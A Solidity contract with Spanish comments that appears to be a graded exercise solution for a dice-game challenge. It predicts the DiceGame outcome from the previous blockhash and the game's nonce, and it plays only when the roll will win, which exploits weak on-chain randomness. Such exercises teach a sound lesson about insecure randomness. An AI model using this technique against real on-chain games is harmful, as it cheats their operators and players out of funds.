pragma solidity >=0.8.0 <0.9.0;  //Do not change the solidity version as it negativly impacts submission grading

import "./DiceGame.sol";
import "hardhat/console.sol";

contract RiggedRoll {

    DiceGame public diceGame;
    address public owner;

    constructor(address payable diceGameAddress) {
        diceGame = DiceGame(diceGameAddress);
        owner = msg.sender;
    }

    // Permite que el contrato reciba ETH
    receive() external payable {}

    // Función para transferir ownership
    function transferOwnership(address newOwner) public {
        require(msg.sender == owner, "Only owner can transfer ownership");
        owner = newOwner;
    }

    // Función principal que predice el resultado y solo juega si va a ganar
    function riggedRoll() public {
        // Verificar que tenemos suficiente ETH para jugar
        require(address(this).balance >= .002 ether, "Not enough ETH to play");
        
        // Predecir el resultado usando la MISMA lógica que DiceGame
        bytes32 prevHash = blockhash(block.number - 1);
        bytes32 hash = keccak256(abi.encodePacked(prevHash, address(diceGame), diceGame.nonce()));
        uint256 roll = uint256(hash) % 16;
        
        console.log("Predicted roll:", roll);
        
        // Solo jugar si vamos a ganar (roll debe ser 0, 1, 2, 3, 4, o 5)
        require(roll <= 5, "Would lose! Not rolling");
        
        // Si llegamos aquí, vamos a ganar, así que jugamos
        diceGame.rollTheDice{value: 0.002 ether}();
    }

    // Función para retirar ETH del contrato (solo el owner)
    function withdraw(address _addr, uint256 _amount) public {
        require(msg.sender == owner, "Only owner can withdraw");
        require(address(this).balance >= _amount, "Insufficient balance");
        
        (bool sent, ) = _addr.call{value: _amount}("");
        require(sent, "Failed to send Ether");
    }

    // Función para consultar el balance del contrato
    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
